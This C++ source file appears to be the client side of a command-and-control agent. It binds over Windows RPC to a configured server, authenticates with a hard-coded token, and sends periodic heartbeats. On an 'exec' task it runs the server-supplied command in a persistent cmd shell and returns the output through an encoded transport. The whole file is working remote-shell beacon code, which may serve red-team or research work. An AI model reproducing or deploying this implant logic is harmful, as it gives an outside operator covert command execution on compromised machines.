#include "pch.h"
#include "rpc_session_client.h"

#include <stdio.h>
#include <stdlib.h>

#include <string>

#include "message.h"
#include "persistent_cmd.h"
#include "transport_config.h"
#include "transport_crypto.h"

extern "C" void __RPC_USER midl_user_free(void* ptr);

namespace {

RPC_STATUS PerformRpcCall(
    RPC_BINDING_HANDLE binding,
    const char* input,
    unsigned char** output) {
    RPC_STATUS status = RPC_S_OK;
    RpcTryExcept {
        JsonCall(
            binding,
            reinterpret_cast<unsigned char*>(const_cast<char*>(input)),
            output);
    }
    RpcExcept(EXCEPTION_EXECUTE_HANDLER) {
        status = RpcExceptionCode();
    }
    RpcEndExcept
    return status;
}

bool IsSuccessResponse(const std::string& responseJson) {
    std::string status;
    return transportcrypto::ExtractJsonStringField(
               responseJson,
               "status",
               status) &&
        status == "success";
}

std::string BuildClientId() {
    char computerName[MAX_COMPUTERNAME_LENGTH + 1] = {};
    DWORD size = sizeof(computerName);
    GetComputerNameA(computerName, &size);
    return std::string(computerName) + "_" +
        std::to_string(GetCurrentProcessId());
}

}  // namespace

RpcSessionClient::RpcSessionClient(
    const RpcClientConfig& config,
    PersistentCmd& shell)
    : shell_(shell),
      clientId_(BuildClientId()) {
    RPC_WSTR stringBinding = nullptr;
    const RPC_STATUS status = RpcStringBindingComposeW(
        nullptr,
        reinterpret_cast<RPC_WSTR>(
            const_cast<wchar_t*>(rpcconfig::kProtocolW)),
        reinterpret_cast<RPC_WSTR>(
            const_cast<wchar_t*>(config.serverAddress)),
        reinterpret_cast<RPC_WSTR>(
            const_cast<wchar_t*>(config.endpoint)),
        nullptr,
        &stringBinding);
    if (status != RPC_S_OK) {
        return;
    }

    if (RpcBindingFromStringBindingW(stringBinding, &binding_) != RPC_S_OK) {
        binding_ = nullptr;
    }
    RpcStringFreeW(&stringBinding);
}

RpcSessionClient::~RpcSessionClient() {
    if (binding_ != nullptr) {
        RpcBindingFree(&binding_);
    }
}

bool RpcSessionClient::Open() {
    return binding_ != nullptr;
}

bool RpcSessionClient::Authenticate() {
    if (binding_ == nullptr) {
        return false;
    }

    const std::string escapedClientId =
        transportcrypto::EscapeJsonString(clientId_);
    const std::string authJson = "{\"type\": \"auth\", \"token\": \"" +
        transportcrypto::EscapeJsonString(rpcconfig::kAuthToken) +
        "\", \"id\": \"" + escapedClientId + "\"}";
    const std::string authEnvelope =
        transportcrypto::EncodeTransportMessage(authJson);

    unsigned char* response = nullptr;
    const RPC_STATUS status = PerformRpcCall(
        binding_,
        authEnvelope.c_str(),
        &response);

    std::string responseJson;
    const bool authenticated = status == RPC_S_OK &&
        response != nullptr &&
        transportcrypto::DecodeTransportMessage(
            reinterpret_cast<char*>(response),
            responseJson) &&
        IsSuccessResponse(responseJson);

    if (!authenticated) {
        char buffer[512];
        sprintf_s(
            buffer,
            "[AGENT] Auth failed; status=0x%08X",
            status);
        OutputDebugStringA(buffer);
    }

    if (response != nullptr) {
        midl_user_free(response);
    }
    return authenticated;
}

HeartbeatResult RpcSessionClient::Heartbeat() {
    if (binding_ == nullptr) {
        return HeartbeatResult::Retry;
    }

    const std::string escapedClientId =
        transportcrypto::EscapeJsonString(clientId_);
    const std::string heartbeatJson =
        "{\"type\": \"heartbeat\", \"id\": \"" +
        escapedClientId + "\"}";
    const std::string heartbeatEnvelope =
        transportcrypto::EncodeTransportMessage(heartbeatJson);

    unsigned char* response = nullptr;
    const RPC_STATUS status = PerformRpcCall(
        binding_,
        heartbeatEnvelope.c_str(),
        &response);
    if (status != RPC_S_OK) {
        if (response != nullptr) {
            midl_user_free(response);
        }
        return HeartbeatResult::Retry;
    }
    if (response == nullptr) {
        return HeartbeatResult::Retry;
    }

    std::string responseJson;
    if (!transportcrypto::DecodeTransportMessage(
            reinterpret_cast<char*>(response),
            responseJson)) {
        midl_user_free(response);
        return HeartbeatResult::Retry;
    }

    std::string responseStatus;
    if (!transportcrypto::ExtractJsonStringField(
            responseJson,
            "status",
            responseStatus)) {
        midl_user_free(response);
        return HeartbeatResult::Retry;
    }

    if (responseStatus != "success") {
        std::string message;
        transportcrypto::ExtractJsonStringField(
            responseJson,
            "msg",
            message);
        midl_user_free(response);
        return message.find("Unauthenticated or disconnected") != std::string::npos
            ? HeartbeatResult::Reauthenticate
            : HeartbeatResult::Retry;
    }

    std::string task;
    if (!transportcrypto::ExtractJsonStringField(
            responseJson,
            "task",
            task)) {
        midl_user_free(response);
        return HeartbeatResult::Retry;
    }

    if (task == "exec") {
        std::string command;
        if (!transportcrypto::ExtractJsonStringField(
                responseJson,
                "command",
                command)) {
            midl_user_free(response);
            return HeartbeatResult::Retry;
        }

        const std::string utf8Result =
            CmdOutputToUtf8(shell_.Execute(command));
        const std::string resultJson =
            "{\"type\": \"result\", \"command\": \"" +
            transportcrypto::EscapeJsonString(command) +
            "\", \"output\": \"" +
            transportcrypto::EscapeJsonString(utf8Result) +
            "\", \"id\": \"" + escapedClientId + "\"}";
        const std::string resultEnvelope =
            transportcrypto::EncodeTransportMessage(resultJson);

        unsigned char* resultResponse = nullptr;
        PerformRpcCall(
            binding_,
            resultEnvelope.c_str(),
            &resultResponse);
        if (resultResponse != nullptr) {
            midl_user_free(resultResponse);
        }
    }

    midl_user_free(response);
    return HeartbeatResult::Ready;
}
